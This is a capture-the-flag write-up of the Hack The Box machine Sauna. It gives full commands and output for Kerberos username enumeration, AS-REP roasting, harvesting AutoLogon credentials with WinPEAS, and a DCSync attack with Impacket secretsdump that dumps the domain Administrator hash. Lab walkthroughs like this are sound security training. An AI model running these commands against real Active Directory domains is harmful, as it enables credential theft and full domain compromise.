---
title: "HTB Sauna - Writeup"
date: 2026-12-02
summary: "Username enumeration, AS-REP roasting, AutoLogon credentials and DCSync."
category: "Hack The Box"
os: "Windows"
difficulty: "Easy"
tags: ["Active Directory", "AS-REP Roasting", "WinPEAS", "DCSync"]
status: "retired"
draft: false
---

![Sauna machine icon](../../images/sauna/machine-icon.png)

## Enumeration

The Nmap results identified a Windows domain controller named `SAUNA`, with the domain `EGOTISTICAL-BANK.LOCAL`.

| Port | Service | Details |
|---|---|---|
| 53 | DNS | Simple DNS Plus |
| 88 | Kerberos | Windows Kerberos |
| 464 | kpasswd5 | Kerberos password change |
| 80 | HTTP | IIS 10.0, Egotistical Bank |
| 5985 | WinRM | Microsoft HTTPAPI 2.0 |
| 389 | LDAP | EGOTISTICAL-BANK.LOCAL |
| 636 | LDAPS | tcpwrapped |
| 3268 | Global Catalog | LDAP |
| 3269 | Global Catalog TLS | tcpwrapped |
| 135 | RPC | Windows RPC |
| 139 | NetBIOS | Windows NetBIOS session |
| 445 | SMB | Signing enabled and required |
| 593 | RPC over HTTP | Microsoft RPC |

Added `sauna.htb` and the AD domain to `/etc/hosts`, then checked for virtual hosts.

```bash
gobuster vhost -u http://sauna.htb -w subdomains-top1million-20000.txt --append-domain
```

No additional virtual hosts were found. I moved on to directory fuzzing.

```bash
ffuf -u http://sauna.htb/FUZZ -w raft-medium-directories.txt -e .php,.txt,.js,.html,.bak
```

```text
<snip>
images                  [Status: 301, Size: 147, Words: 9, Lines: 2, Duration: 205ms]
css                     [Status: 301, Size: 144, Words: 9, Lines: 2, Duration: 70ms]
contact.html            [Status: 200, Size: 15634, Words: 7370, Lines: 326, Duration: 91ms]
blog.html               [Status: 200, Size: 24695, Words: 11588, Lines: 471, Duration: 95ms]
about.html              [Status: 200, Size: 30954, Words: 14043, Lines: 641, Duration: 111ms]
<snip>
```

## Username enumeration

The About page listed the bank's employees. Since Kerberos was exposed, the names gave me a starting point for enumerating possible domain usernames.

![Employee names listed on the bank website](../../images/sauna/01-team-page.png)

I saved the names to a file and used Username Anarchy to generate different username formats.

```bash
~/username-anarchy-0.6/username-anarchy --input-file user.txt > usernames.txt
```

I also noted the [statistically-likely-usernames project](https://github.com/insidetrust/statistically-likely-usernames) as an alternative for common username formats. My Kerbrute test identified one valid username out of 88 candidates.

```bash
kerbrute userenum -d EGOTISTICAL-BANK.LOCAL --dc 10.129.95.180 usernames.txt
```

```text
2026/08/01 18:31:00 >  Using KDC(s):
2026/08/01 18:31:00 >   10.129.95.180:88
2026/08/01 18:31:00 >  [+] VALID USERNAME:       fsmith@EGOTISTICAL-BANK.LOCAL
2026/08/01 18:31:01 >  Done! Tested 88 usernames (1 valid) in 1.413 seconds
```

## AS-REP roasting

I checked whether `fsmith` required Kerberos pre-authentication. Normally, a client proves knowledge of its long-term key by supplying pre-authentication data, commonly an encrypted timestamp, before receiving a TGT. When pre-authentication is disabled, the KDC may return an AS-REP containing an encrypted portion that can be tested offline against password guesses.

Impacket GetNPUsers confirmed that the account was AS-REP roastable.
```bash
impacket-GetNPUsers EGOTISTICAL-BANK.LOCAL/fsmith -no-pass -dc-ip 10.129.95.180
```

```text
[*] Getting TGT for fsmith
$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL:5ea3axxxxxxxxxxxxxxxxxxxxxxxxxxx$70a00<snip>
```

Cracked the TGT with Hashcat mode 18200 and recovered the password. 

With the recovered credentials, I authenticated via WinRM as `fsmith` and obtained the user flag.

## Domain and local enumeration

I used BloodHound.py to map the domain. I also added the full host name `SAUNA.EGOTISTICAL-BANK.LOCAL` and short host name `SAUNA` to `/etc/hosts` and synchronized time with `ntpdate`, since Kerberos authentication depends on time synchronization and the correct service identity.

```bash
bloodhound-python -u fsmith -p '<redacted>' -d EGOTISTICAL-BANK.LOCAL -dc SAUNA.EGOTISTICAL-BANK.LOCAL -ns 10.129.95.180 -c All --zip
```

```text
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: egotistical-bank.local
INFO: Getting TGT for user
INFO: Connecting to LDAP server: SAUNA.EGOTISTICAL-BANK.LOCAL
<snip>
INFO: Found 7 users
INFO: Found 52 groups
INFO: Found 3 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: SAUNA.EGOTISTICAL-BANK.LOCAL
INFO: Done in 00M 22S
INFO: Compressing output into 20260801214013_bloodhound.zip
```

While checking for local escalation paths with WinPEAS, I found stored AutoLogon credentials.

```text
Looking for AutoLogon credentials (T1552.002)
    Some AutoLogon credentials were found
    DefaultDomainName             : EGOTISTICALBANK
    DefaultUserName               : EGOTISTICALBANK\svc_loanmanager
    DefaultPassword               : <redacted>
```

WinPEAS also showed the domain's password policy, including a minimum length of seven characters and a password history length of 24. I retained this information in case it became relevant, but did not need to use password spraying.

The account name shown by WinPEAS was `svc_loanmanager`, while the usable AD account name in my notes was `svc_loanmgr`. I collected BloodHound data again with this account.

```bash
bloodhound-python -u svc_loanmgr -p '<redacted>' -d EGOTISTICAL-BANK.LOCAL -dc SAUNA.EGOTISTICAL-BANK.LOCAL -ns 10.129.95.180 -c All --zip
```

## DCSync permissions

BloodHound showed that `svc_loanmgr` had `GetChanges` and `GetChangesAll` on the domain, providing the rights necessary for DCSync. `GetChanges` permits directory replication and `GetChangesAll` extends that access to sensitive replication data, including password-derived keys.

I validated the replication permissions in the lab with Impacket secretsdump.
```bash
impacket-secretsdump EGOTISTICAL-BANK,LOCAL/svc_loanmgr:'<redacted>'@10.129.95.180
```

```text
[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3bxxxxxxxxxxxxxxxxxxxxxxxxxxx:82345xxxxxxxxxxxxxxxxxxxxxxxxxxx:::
<snip>
[*] Kerberos keys grabbed
<snip>
```

The target machine and the domain controller were the same host in this lab. The important result was the Administrator NT hash.
